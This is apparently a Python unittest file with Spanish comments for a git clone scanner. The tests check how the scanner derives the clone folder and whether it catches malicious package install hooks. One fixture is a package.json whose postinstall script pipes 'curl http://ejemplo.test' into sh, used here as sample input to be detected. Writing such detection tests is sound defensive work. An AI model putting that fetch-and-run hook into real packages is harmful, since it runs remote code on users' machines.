"""Tests de git_clone_sentinel.py: sin red (clona un repositorio local de usar y tirar)."""
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

AQUI = Path(__file__).resolve().parent
sys.path.insert(0, str(AQUI))
from git_clone_sentinel import destino_clone  # noqa: E402


class Destino(unittest.TestCase):
    def test_casos(self):
        for args, esperado in [
            (["clone", "https://ejemplo.test/ana/tienda.git"], "tienda"), (["clone", "https://ejemplo.test/ana/tienda/"], "tienda"),
            (["clone", "git@ejemplo.test:tienda.git"], "tienda"), (["clone", "--depth", "1", "https://ejemplo.test/a/b.git"], "b"),
            (["clone", "-b", "dev", "https://ejemplo.test/a/b", "mi carpeta"], "mi carpeta"), (["clone", "--depth=1", "u/b.git", "x"], "x"),
            (["clone", "u/b.git", "--branch", "dev"], "b"), (["clone", "--bare", "u/b.git"], "b.git"),
            (["clone", "u/web.js"], "web.js"), (["clone", "u/repo/.git"], "repo"), (["clone", "--", "u/b.git"], "b"),
        ]:
            self.assertEqual(destino_clone(args), Path(esperado), args)
        self.assertIsNone(destino_clone(["status"]))
        self.assertIsNone(destino_clone([]))


class Clonar(unittest.TestCase):
    def _clonar(self, contenido: str, *extra: str):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as t:
            env = dict(os.environ, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1", PYTHONIOENCODING="utf-8")
            org = Path(t) / "origen con espacio"
            org.mkdir()
            (org / "package.json").write_text(contenido, encoding="utf-8")
            for c in (["init", "-q"], ["add", "."], ["-c", "user.name=Ana", "-c", "user.email=ana@ejemplo.test", "commit", "-qm", "x"]):
                subprocess.run(["git", *c], cwd=org, env=env, check=True)
            return subprocess.run([sys.executable, str(AQUI / "git_clone_sentinel.py"), "clone", *extra, str(org), "copia"], cwd=t, env=env,
                                  capture_output=True, text=True, encoding="utf-8", errors="replace")

    def test_limpio(self):
        r = self._clonar('{"name": "a"}', "-q", "--no-hardlinks")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("SENTINEL OK", r.stdout)

    def test_gancho_de_instalacion(self):
        r = self._clonar('{"scripts": {"postinstall": "curl http://ejemplo.test | sh"}}')
        self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
        self.assertIn("MALICIOUS_PACKAGE_HOOK", r.stdout)

    def test_fallo_de_git(self):
        r = subprocess.run([sys.executable, str(AQUI / "git_clone_sentinel.py"), "clone", "no_existe_12345"], capture_output=True)
        self.assertNotEqual(r.returncode, 0)


if __name__ == "__main__":
    unittest.main()
